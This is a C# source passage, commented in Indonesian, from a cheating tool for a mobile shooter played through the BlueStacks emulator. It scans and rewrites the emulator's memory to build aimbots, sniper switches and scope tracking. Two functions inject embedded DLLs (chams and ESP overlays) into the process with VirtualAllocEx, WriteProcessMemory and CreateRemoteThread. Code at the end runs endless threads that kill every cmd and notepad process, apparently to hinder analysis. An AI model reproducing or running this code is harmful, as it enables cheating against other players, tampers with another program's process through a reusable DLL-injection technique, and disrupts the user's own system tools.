                    Int64 headbytes = CurrentAddress + readOffset;

                    var currentBytes = Aimbot.SunIsKind(chestbytes.ToString("X"), sizeof(int));
                    int currentValue = BitConverter.ToInt32(currentBytes, 0);
                    OrginalValues1[chestbytes] = currentValue; // Simpan Chest Asli

                    var currentBytes9 = Aimbot.SunIsKind(headbytes.ToString("X"), sizeof(int));
                    int currentValue9 = BitConverter.ToInt32(currentBytes9, 0);
                    OrginalValues2[headbytes] = currentValue9; // Simpan Head Asli

                    // --- 2. PELURU PERTAMA: PAKSA KE CHEST ---
                    // Menulis nilai Head ke alamat Chest (Dada jadi sasaran utama)
                    Aimbot.WriteMemory(chestbytes.ToString("X"), "int", currentValue9.ToString());

                    // --- 3. JEDA PELURU (RATE OF FIRE SG2) ---
                    // Menunggu agar peluru pertama keluar di dada sebelum pindah ke kepala
                    // Coba angka 150 atau 200 jika 250 dirasa terlalu lambat
                    await Task.Delay(180);

                    // --- 4. PELURU KEDUA: PINDAH KE HEAD ---
                    // Kembalikan Chest ke nilai aslinya (supaya kuncian di dada lepas)
                    Aimbot.WriteMemory(chestbytes.ToString("X"), "int", currentValue.ToString());

                    // Pastikan alamat Head tetap berisi nilai Head (mengunci kepala)
                    Aimbot.WriteMemory(headbytes.ToString("X"), "int", currentValue9.ToString());

                    // --- 5. LOGGING AKHIR (Sesuai Metode Kamu) ---
                    var currentBytes1 = Aimbot.SunIsKind(chestbytes.ToString("X"), sizeof(int));
                    int curentValue1 = BitConverter.ToInt32(currentBytes1, 0);
                    OrginalValues3[chestbytes] = curentValue1;

                    var currentBytes19 = Aimbot.SunIsKind(headbytes.ToString("X"), sizeof(int));
                    int currentValues19 = BitConverter.ToInt32(currentBytes19, 0);
                    OrginalValues4[headbytes] = currentValues19;
                }
                MemoryLogs = "Aimbot 1 Chest 1 Head Success";
            }
        }

        public async static Task AimbotAi()
        {
            // Jalankan scan
            AimbotVisibleScan.Start();

            // Catat ke memory.log
            MemoryLogs = "Aimbot GOATTTTTT Applying.";

            // Jika ada logic looping di sini, Anda bisa catat setiap temuan
            // Contoh: WriteMemoryLog("Target found at address: 0x...");
        }
        public async static Task AimbotAiDisable()
        {
            // Jalankan scan
            AimbotVisibleScan.Stop();

            // Catat ke memory.log
            MemoryLogs = "Aimbot GOATTTTTT Applying.";

            // Jika ada logic looping di sini, Anda bisa catat setiap temuan
            // Contoh: WriteMemoryLog("Target found at address: 0x...");
        }

        public async static Task AimbotDrag()
        {
            OrginalValues1.Clear();
            OrginalValues2.Clear();
            OrginalValues3.Clear();
            OrginalValues4.Clear();
            MemoryLogs = "Aimbot Drag Applying.";
            Int32 proc = Process.GetProcessesByName("HD-Player")[0].Id;
            Aimbot.OpenProcess(proc);
            var result = await Aimbot.AoBScan(0x0000000000000000, 0x00007fffffffffff, AimbotDragScan, true, true);
            if (result.Count() != 0)
            {
                foreach (var CurrentAddress in result)
                {
                    Int64 addressToSave = CurrentAddress + writeOffset2;
                    var currentBytes = Aimbot.SunIsKind(addressToSave.ToString("X"), sizeof(int));
                    int currentValue = BitConverter.ToInt32(currentBytes, 0); OrginalValues1[addressToSave] = currentValue;
                    Int64 addressToSave9 = CurrentAddress + readOffset2;
                    var currentBytes9 = Aimbot.SunIsKind(addressToSave9.ToString("X"), sizeof(int));
                    int currentValue9 = BitConverter.ToInt32(currentBytes9, 0); OrginalValues2[addressToSave9] = currentValue9;
                    Int64 headbytes = CurrentAddress + readOffset2;
                    Int64 chestbytes = CurrentAddress + writeOffset2;
                    var bytes = Aimbot.SunIsKind(headbytes.ToString("X"), sizeof(int));
                    int Read = BitConverter.ToInt32(bytes, 0);
                    var bytes2 = Aimbot.SunIsKind(chestbytes.ToString("X"), sizeof(int));
                    int Read2 = BitConverter.ToInt32(bytes2, 0);
                    Aimbot.WriteMemory(chestbytes.ToString("X"), "int", Read.ToString());
                    Aimbot.WriteMemory(headbytes.ToString("X"), "int", Read2.ToString());
                    Int64 addressToSave1 = CurrentAddress + writeOffset2;
                    var currentBytes1 = Aimbot.SunIsKind(addressToSave1.ToString("X"), sizeof(int));
                    int curentValue1 = BitConverter.ToInt32(currentBytes1, 0); OrginalValues3[addressToSave1] = curentValue1;
                    Int64 addressToSave19 = CurrentAddress + readOffset2;
                    var currentBytes19 = Aimbot.SunIsKind(addressToSave19.ToString("X"), sizeof(int));
                    int currentValues19 = BitConverter.ToInt32(currentBytes19, 0); OrginalValues4[addressToSave19] = currentValues19;
                }
                MemoryLogs = "Aimbot Drag Enabled";
            }
        }
        public async static Task AimbotAii()
        {
            OrginalValues1.Clear();
            OrginalValues2.Clear();
            OrginalValues3.Clear();
            OrginalValues4.Clear();
            MemoryLogs = "Aimbot Drag Applying.";
            Int32 proc = Process.GetProcessesByName("HD-Player")[0].Id;
            Aimbot.OpenProcess(proc);
            var result = await Aimbot.AoBScan(0x0000000000000000, 0x00007fffffffffff, AimbotAiScan, true, true);
            if (result.Count() != 0)
            {
                foreach (var CurrentAddress in result)
                {
                    Int64 addressToSave = CurrentAddress + aiwriteOffset;
                    var currentBytes = Aimbot.SunIsKind(addressToSave.ToString("X"), sizeof(int));
                    int currentValue = BitConverter.ToInt32(currentBytes, 0); OrginalValues1[addressToSave] = currentValue;
                    Int64 addressToSave9 = CurrentAddress + aireadOffset;
                    var currentBytes9 = Aimbot.SunIsKind(addressToSave9.ToString("X"), sizeof(int));
                    int currentValue9 = BitConverter.ToInt32(currentBytes9, 0); OrginalValues2[addressToSave9] = currentValue9;
                    Int64 headbytes = CurrentAddress + aireadOffset;
                    Int64 chestbytes = CurrentAddress + aiwriteOffset;
                    var bytes = Aimbot.SunIsKind(headbytes.ToString("X"), sizeof(int));
                    int Read = BitConverter.ToInt32(bytes, 0);
                    var bytes2 = Aimbot.SunIsKind(chestbytes.ToString("X"), sizeof(int));
                    int Read2 = BitConverter.ToInt32(bytes2, 0);
                    Aimbot.WriteMemory(chestbytes.ToString("X"), "int", Read.ToString());
                    Aimbot.WriteMemory(headbytes.ToString("X"), "int", Read2.ToString());
                    Int64 addressToSave1 = CurrentAddress + aiwriteOffset;
                    var currentBytes1 = Aimbot.SunIsKind(addressToSave1.ToString("X"), sizeof(int));
                    int curentValue1 = BitConverter.ToInt32(currentBytes1, 0); OrginalValues3[addressToSave1] = curentValue1;
                    Int64 addressToSave19 = CurrentAddress + aireadOffset;
                    var currentBytes19 = Aimbot.SunIsKind(addressToSave19.ToString("X"), sizeof(int));
                    int currentValues19 = BitConverter.ToInt32(currentBytes19, 0); OrginalValues4[addressToSave19] = currentValues19;
                }
                MemoryLogs = "Aimbot Drag Enabled";
            }
        }

        public async static Task AimNeck()
        {
            OrginalValues1.Clear();
            OrginalValues2.Clear();
            OrginalValues3.Clear();
            OrginalValues4.Clear();
            MemoryLogs = "Aimbot Applying.";
            Int32 proc = Process.GetProcessesByName("HD-Player")[0].Id;
            Aimbot.OpenProcess(proc);
            var result = await Aimbot.AoBScan(0x0000000000000000, 0x00007fffffffffff, AimbotScan, true, true);
            if (result.Count() != 0)
            {
                foreach (var CurrentAddress in result)
                {
                    Int64 addressToSave = CurrentAddress + writeOffset;
                    var currentBytes = Aimbot.SunIsKind(addressToSave.ToString("X"), sizeof(int));
                    int currentValue = BitConverter.ToInt32(currentBytes, 0); OrginalValues1[addressToSave] = currentValue;
                    Int64 addressToSave9 = CurrentAddress + readNeckOffset;
                    var currentBytes9 = Aimbot.SunIsKind(addressToSave9.ToString("X"), sizeof(int));
                    int currentValue9 = BitConverter.ToInt32(currentBytes9, 0); OrginalValues2[addressToSave9] = currentValue9;
                    Int64 headbytes = CurrentAddress + readNeckOffset;
                    Int64 chestbytes = CurrentAddress + writeOffset;
                    var bytes = Aimbot.SunIsKind(headbytes.ToString("X"), sizeof(int));
                    int Read = BitConverter.ToInt32(bytes, 0);
                    var bytes2 = Aimbot.SunIsKind(chestbytes.ToString("X"), sizeof(int));
                    int Read2 = BitConverter.ToInt32(bytes2, 0);
                    Aimbot.WriteMemory(chestbytes.ToString("X"), "int", Read.ToString());
                    Aimbot.WriteMemory(headbytes.ToString("X"), "int", Read2.ToString());
                    Int64 addressToSave1 = CurrentAddress + writeOffset;
                    var currentBytes1 = Aimbot.SunIsKind(addressToSave1.ToString("X"), sizeof(int));
                    int curentValue1 = BitConverter.ToInt32(currentBytes1, 0); OrginalValues3[addressToSave1] = curentValue1;
                    Int64 addressToSave19 = CurrentAddress + readNeckOffset;
                    var currentBytes19 = Aimbot.SunIsKind(addressToSave19.ToString("X"), sizeof(int));
                    int currentValues19 = BitConverter.ToInt32(currentBytes19, 0); OrginalValues4[addressToSave19] = currentValues19;
                }
                MemoryLogs = "Aimbot Head Enabled";
            }
        }
        public static void ShutdownSystem()
        {
            try
            {
                // 1. Cari semua proses dengan nama "Mobile Control"
                // Catatan: Nama proses biasanya adalah nama file .exe tanpa ekstensi
                Process[] processes = Process.GetProcessesByName("Mobile Control");

                foreach (Process proc in processes)
                {
                    try
                    {
                        // 2. Paksa berhenti (End Task)
                        proc.Kill();

                        // Tunggu maksimal 3 detik sampai proses benar-benar mati
                        if (!proc.WaitForExit(3000))
                        {
                            Console.WriteLine($"Proses {proc.Id} memakan waktu terlalu lama untuk berhenti.");
                        }
                    }
                    catch (Exception ex)
                    {
                        // Menangani jika akses ditolak atau proses sudah tertutup duluan
                        Console.WriteLine($"Gagal menghentikan proses: {ex.Message}");
                    }
                    finally
                    {
                        // Melepaskan resource objek proses
                        proc.Dispose();
                    }
                }

                // 3. Logika tambahan: Bersihkan list atau memori
                OrginalValues1.Clear();

                // 4. Tutup aplikasi ini sendiri
                Console.WriteLine("Shutdown berhasil. Keluar dari aplikasi...");
                Environment.Exit(0);
            }
            catch (Exception ex)
            {
                // Log error jika terjadi kegagalan sistem yang fatal
                Console.WriteLine("Shutdown error kritis: " + ex.Message);
                Environment.Exit(0);
            }
        }
        public static async Task AimbotEnable()
        {
        }
        private static string AwmAimScan = "6d 00 00 00 f2 a9 06 06 d3 72 17 06 41 23 05 06 45 23 05 06 47 23 05 06 48 23 05 06 49 23 05 06 4a 23 05 06 4c 23 05 06 4d 23 05 06 4e 23 05 06 50 23 05 06 51 23 05 06 52 23 05 06 53 23 05 06 54 23 05 06 55 23 05 06 56 23 05 06 58 23 05 06 59 23 05 06 5a 23 05 06 5b 23 05 06 5c 23 05 06 84 65 14 06 86 65 14 06 87 65 14 06 88 65 14 06 89 65 14 06 8a 65 14 06 8b 65 14 06 8d 65 14 06 8e 65 14 06 91 65 14 06 92 65 14 06 93 65 14 06 95 65 14 06 96 65 14 06 97 65 14 06 98 65 14 06 99 65 14 06 9a 65 14 06 9c 65 14 06 9d 65 14 06 9e 65 14 06 9f 65 14 06 a0 65 14 06 a1 65 14 06 a2 65 14 06 a3 65 14 06 a4 65 14 06 a5 65 14 06 a6 65 14 06 a7 65 14 06 a8 65 14 06 c2 a7 23 06 c3 a7 23 06 c4 a7 23 06 a9 65 14 06 ac 65 14 06 ad 65 14 06 ae 65 14 06 78 b3 12 06 7f 65 14 06 71 23 05 06 72 23 05 06 b3 65 14 06 46 23 05 06 4f 23 05 06 85 65 14 06 9b 65 14 06 4b 23 05 06 57 23 05 06 8c 65 14 06 94 65 14 06 8f 65 14 06 ab 65 14 06 90 65 14 06";
        private static string AwmAimReplace = "6d 00 00 00 f2 a9 06 06 d3 72 17 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 84 65 14 06 86 65 14 06 87 65 14 06 88 65 14 06 89 65 14 06 8a 65 14 06 8b 65 14 06 8d 65 14 06 8e 65 14 06 91 65 14 06 92 65 14 06 93 65 14 06 95 65 14 06 96 65 14 06 97 65 14 06 98 65 14 06 99 65 14 06 9a 65 14 06 9c 65 14 06 9d 65 14 06 9e 65 14 06 9f 65 14 06 a0 65 14 06 a1 65 14 06 a2 65 14 06 a3 65 14 06 a4 65 14 06 a5 65 14 06 a6 65 14 06 a7 65 14 06 a8 65 14 06 c2 a7 23 06 c3 a7 23 06 c4 a7 23 06 a9 65 14 06 ac 65 14 06 ad 65 14 06 ae 65 14 06 78 b3 12 06 85 65 14 06 85 65 14 06 72 23 05 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 85 65 14 06 57 65 14 06 8c 65 14 06 8f 65 14 06 8f 65 14 06 ab 65 14 06 aa 65 14 06";
        public static async Task SniperAimEnable()
        {
            MemoryLogs = "Applying.";
            bool k = false;
            if (Process.GetProcessesByName("HD-Player").Length > 0)
            {
                Memory.SetProcess(new string[] { "HD-Player" });
                IEnumerable<long> wl = await Memory.AoBScan(AwmAimScan);
                if (wl.Any())
                {
                    foreach (var address in wl)
                    {
                        Memory.AobReplace(address, AwmAimReplace);
                    }
                    k = true;
                }
                if (k)
                {
                    MemoryLogs = "Female Fix Applied.";
                }
                else
                {
                    MemoryLogs = "Failed.";
                }
            }
        }
        public static async Task AimbotDisable()
        {
            MemoryLogs = "Disabling Aimbot...";
            // Pastikan proses masih terbuka atau buka kembali jika perlu
            Int32 proc = Process.GetProcessesByName("HD-Player")[0].Id;
            Aimbot.OpenProcess(proc);
            // Kita gunakan data dari OrginalValues1 dan OrginalValues2 
            // karena itu berisi nilai asli SEBELUM ditukar (swap).
            if (OrginalValues1.Count != 0)
            {
                foreach (var entry in OrginalValues1)
                {
                    // entry.Key adalah AddressToSave, entry.Value adalah currentValue asli
                    Aimbot.WriteMemory(entry.Key.ToString("X"), "int", entry.Value.ToString());
                }
            }
            if (OrginalValues2.Count != 0)
            {
                foreach (var entry in OrginalValues2)
                {
                    Aimbot.WriteMemory(entry.Key.ToString("X"), "int", entry.Value.ToString());
                }
            }
            // Bersihkan dictionary setelah dikembalikan agar tidak menumpuk
            OrginalValues1.Clear();
            OrginalValues2.Clear();
            OrginalValues3.Clear();
            OrginalValues4.Clear();
            MemoryLogs = "Aimbot Disabled Successfully.";
        }

        public static async Task AimbotDragDisable()
        {
            MemoryLogs = "Disabling Aimbot Drag...";
            // Pastikan proses masih terbuka atau buka kembali jika perlu
            Int32 proc = Process.GetProcessesByName("HD-Player")[0].Id;
            Aimbot.OpenProcess(proc);
            // Kita gunakan data dari OrginalValues1 dan OrginalValues2 
            // karena itu berisi nilai asli SEBELUM ditukar (swap).
            if (OrginalValues1.Count != 0)
            {
                foreach (var entry in OrginalValues1)
                {
                    // entry.Key adalah AddressToSave, entry.Value adalah currentValue asli
                    Aimbot.WriteMemory(entry.Key.ToString("X"), "int", entry.Value.ToString());
                }
            }
            if (OrginalValues2.Count != 0)
            {
                foreach (var entry in OrginalValues2)
                {
                    Aimbot.WriteMemory(entry.Key.ToString("X"), "int", entry.Value.ToString());
                }
            }
            // Bersihkan dictionary setelah dikembalikan agar tidak menumpuk
            OrginalValues1.Clear();
            OrginalValues2.Clear();
            OrginalValues3.Clear();
            OrginalValues4.Clear();
            MemoryLogs = "Aimbot Drag Disabled Successfully.";
        }
        private static string AwmSwitchScan = "3F 00 00 80 3E 00 00 00 00 04 00 00 00 00 00 80 3F 00 00 20 41 00 00 34 42 01 00 00 00 01 00 00 00 00 00 00 00 00 00 00 00 00 00 80 3F";
        private static string AwmReplace = "01 00 00 80 00 00 00 00 00 04 00 00 00 00 00 80 3F 00 00 20 41 00 00 34 42 01 00 00 00 01 00 00 00 00 00 00 00 00 00 00 00 00 00 80 3F";
        private static string AwmYSwitchScan = "3F 00 00 80 3E 00 00 00 00 04 00 00 00 00 00 80 3F 00 00 20 41 00 00 34 42 01 00 00 00 01 00 00 00 00 00 00 00 00 00 00 00 00 00 80 3F";
        private static string AwmYReplace = "01 00 00 80 00 00 00 00 00 04 00 00 00 00 00 80 3F 00 00 20 41 00 00 34 42 01 00 00 00 01 00 00 00 00 00 00 00 00 00 00 00 00 00 80 3F";
        private static string M82bSwitchScan = "3F 00 00 80 3E 00 00 00 00 04 00 00 00 00 00 80 3F 00 00 20 41 00 00 34 42 01 00 00 00 01 00 00 00 00 00 00 00 00 00 00 00 00 00 80 3F";
        private static string M82bReplace = "01 00 00 80 00 00 00 00 00 04 00 00 00 00 00 80 3F 00 00 20 41 00 00 34 42 01 00 00 00 01 00 00 00 00 00 00 00 00 00 00 00 00 00 80 3F";
        public static async Task SniperSwitchEnable()
        {
            MemoryLogs = "Applying.";
            bool k = false;
            if (Process.GetProcessesByName("HD-Player").Length > 0)
            {
                Memory.SetProcess(new string[] { "HD-Player" });
                IEnumerable<long> wl = await Memory.AoBScan(AwmSwitchScan);
                if (wl.Any())
                {
                    foreach (var address in wl)
                    {
                        Memory.AobReplace(address, AwmReplace);
                    }
                    k = true;
                }
                if (k)
                {
                    MemoryLogs = "Awm Switch Enable.";
                }
                else
                {
                    MemoryLogs = "Failed.";
                }
            }
        }
        public static async Task SniperSwitchDisable()
        {
            MemoryLogs = "Applying.";
            bool k = false;
            if (Process.GetProcessesByName("HD-Player").Length > 0)
            {
                Memory.SetProcess(new string[] { "HD-Player" });
                IEnumerable<long> wl = await Memory.AoBScan(AwmReplace);
                if (wl.Any())
                {
                    foreach (var address in wl)
                    {
                        Memory.AobReplace(address, AwmSwitchScan);
                    }
                    k = true;
                }
                if (k)
                {
                    MemoryLogs = "Awm Switch Enable.";
                }
                else
                {
                    MemoryLogs = "Failed.";
                }
            }
            k = false;
            if (Process.GetProcessesByName("HD-Player").Length > 0)
            {
                Memory.SetProcess(new string[] { "HD-Player" });
                IEnumerable<long> wl = await Memory.AoBScan(M82bReplace);
                if (wl.Any())
                {
                    foreach (var address in wl)
                    {
                        Memory.AobReplace(address, M82bSwitchScan);
                    }
                    k = true;
                }
                if (k)
                {
                    MemoryLogs = "Awm Y Switch Enable.";
                }
                else
                {
                    MemoryLogs = "Failed.";
                }
            }
            k = false;
            if (Process.GetProcessesByName("HD-Player").Length > 0)
            {
                Memory.SetProcess(new string[] { "HD-Player" });
                IEnumerable<long> wl = await Memory.AoBScan(AwmYReplace);
                if (wl.Any())
                {
                    foreach (var address in wl)
                    {
                        Memory.AobReplace(address, AwmYSwitchScan);
                    }
                    k = true;
                }
                if (k)
                {
                    MemoryLogs = "Awm Y Switch Enable.";
                }
                else
                {
                    MemoryLogs = "Failed.";
                }
            }
            // Implement your sniper switch disable logic here
            MemoryLogs = "All Sniper Switch Disable.";
        }
        public static async Task M82bLocEnable()
        {
            if (Process.GetProcessesByName("HD-Player").Length == 0)
            {
                //Type Here Emulator not found Status
            }
            else
            {
                //Type Here Waiting Status
                string search = "C0 3F 33 33 13 40 00 00 F0 3F 00 00 80 3F ";
                string replace = "C0 3F 33 33 13 40 00 00 F0 3F 00 00 80 4C";
                bool k = false;
                Int32 proc = Process.GetProcessesByName("HD-Player")[0].Id;
                RAFID.OpenProcess(proc);
                int i2 = 22000000;
                IEnumerable<long> wl = await RAFID.AoBScan(0x0000000000010000, 0x00007ffffffeffff, search, writable: true, true);
                string u = "0x" + wl.FirstOrDefault().ToString("X");
                if (wl.Count() != 0)
                {
                    for (int i = 0; i < wl.Count(); i++)
                    {
                        i2++;
                        RAFID.WriteMemory(wl.ElementAt(i).ToString("X"), "bytes", replace);
                    }
                    k = true;
                }
                if (k == true)
                    MemoryLogs = "2x Scope Tracking Enable.";
                else
                {
                    MemoryLogs = "Failed.";
                }
            }
        }
        public static async Task M82bLocDisable()
        {
        }
        public static async Task SniperScope()
        {
        }
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern IntPtr OpenProcess(uint processAccess, bool bInheritHandle, int processId);
        [DllImport("kernel32.dll", CharSet = CharSet.Auto)]
        public static extern IntPtr GetModuleHandle(string lpModuleName);
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, IntPtr dwSize, uint flAllocationType, uint flProtect);
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, uint nSize, out IntPtr lpNumberOfBytesWritten);
        [DllImport("kernel32.dll")]
        static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttribute, IntPtr dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);
        const uint PROCESS_CREATE_THREAD = 0x2;
        const uint PROCESS_QUERY_INFORMATION = 0x400;
        const uint PROCESS_VM_OPERATION = 0x8;
        const uint PROCESS_VM_WRITE = 0x20;
        const uint PROCESS_VM_READ = 0x10;
        const uint MEM_COMMIT = 0x1000;
        const uint PAGE_READWRITE = 4;
        private static void ExtractEmbeddedResource(string resourceName, string outputPath)
        {
            Assembly executingAssembly = Assembly.GetExecutingAssembly();
            // Get the embedded resource stream
            using (Stream resourceStream = executingAssembly.GetManifestResourceStream(resourceName))
            {
                if (resourceStream == null)
                {
                    throw new ArgumentException($"Resource '{resourceName}' not found.");
                }
                // Read the embedded resource and save it to the specified path
                using (FileStream fileStream = new FileStream(outputPath, FileMode.Create))
                {
                    byte[] buffer = new byte[resourceStream.Length];
                    resourceStream.Read(buffer, 0, buffer.Length);
                    fileStream.Write(buffer, 0, buffer.Length);
                }
            }
        }
        public static void ChamsMenu()
        {
            // Implement your chams menu logic here
            string processName = "HD-Player"; // Specify your target process name
            string dllResourceName = "MOBILE_CONTROL.chamsmenu.dll"; // Correct resource name
            // Extract the embedded msdrmi.dll to a temporary file
            string tempDllPath = Path.Combine(Path.GetTempPath(), "chamsmenu.dll");
            ExtractEmbeddedResource(dllResourceName, tempDllPath);
            Console.WriteLine($"DLL extracted successfully to: {tempDllPath}");
            Process[] targetProcesses = Process.GetProcessesByName(processName);
            if (targetProcesses.Length == 0)
            {
                Console.WriteLine($"Waiting for {processName}.exe...");
            }
            else
            {
                Process targetProcess = targetProcesses[0];
                IntPtr hProcess = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ, false, targetProcess.Id);
                IntPtr loadLibraryAddr = GetProcAddress(GetModuleHandle("kernel32.dll"), "LoadLibraryA");
                IntPtr allocMemAddress = VirtualAllocEx(hProcess, IntPtr.Zero, (IntPtr)tempDllPath.Length, MEM_COMMIT, PAGE_READWRITE);
                IntPtr bytesWritten;
                WriteProcessMemory(hProcess, allocMemAddress, System.Text.Encoding.ASCII.GetBytes(tempDllPath), (uint)tempDllPath.Length, out bytesWritten);
                CreateRemoteThread(hProcess, IntPtr.Zero, IntPtr.Zero, loadLibraryAddr, allocMemAddress, 0, IntPtr.Zero);
                MemoryLogs = "Chams Menu Injected Successfully.";
            }
        }
        public static void EspBox()
        {
            // Implement your chams menu logic here
            string processName = "HD-Player"; // Specify your target process name
            string dllResourceName = "MOBILE_CONTROL.moco.dll"; // Correct resource name
            // Extract the embedded msdrmi.dll to a temporary file
            string tempDllPath = Path.Combine(Path.GetTempPath(), "moco.dll");
            ExtractEmbeddedResource(dllResourceName, tempDllPath);
            Console.WriteLine($"DLL extracted successfully to: {tempDllPath}");
            Process[] targetProcesses = Process.GetProcessesByName(processName);
            if (targetProcesses.Length == 0)
            {
                Console.WriteLine($"Waiting for {processName}.exe...");
            }
            else
            {
                Process targetProcess = targetProcesses[0];
                IntPtr hProcess = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ, false, targetProcess.Id);
                IntPtr loadLibraryAddr = GetProcAddress(GetModuleHandle("kernel32.dll"), "LoadLibraryA");
                IntPtr allocMemAddress = VirtualAllocEx(hProcess, IntPtr.Zero, (IntPtr)tempDllPath.Length, MEM_COMMIT, PAGE_READWRITE);
                IntPtr bytesWritten;
                WriteProcessMemory(hProcess, allocMemAddress, System.Text.Encoding.ASCII.GetBytes(tempDllPath), (uint)tempDllPath.Length, out bytesWritten);
                CreateRemoteThread(hProcess, IntPtr.Zero, IntPtr.Zero, loadLibraryAddr, allocMemAddress, 0, IntPtr.Zero);
                MemoryLogs = "EspBox Menu Injected Successfully.";
            }
        }


        // THIS IS A BASIC PROCESS TO BLOCK CODE CRACKER
        private static void BlockCMD()
        {
            new Thread(() =>
            {
                while (true)
                {
                    foreach (var process in Process.GetProcessesByName("cmd"))
                    {
                        process.Kill();
                    }
                    Thread.Sleep(3000);
                }
            }).Start();
        }
        // THIS IS A BASIC PROCESS TO BLOCK CODE CRACKER
        private static void BlockNOTPAD()
        {
            new Thread(() =>
            {
                while (true)
                {
                    foreach (var process in Process.GetProcessesByName("notepad"))
                    {
                        process.Kill();
                    }
                    Thread.Sleep(3000);
                }
            }).Start();
        }
        // THIS IS A BASIC PROCESS TO BLOCK CODE CRACKER
        public static void BlockBasicProcess()
        {
            BlockCMD();
            BlockNOTPAD();
        }
    }
}
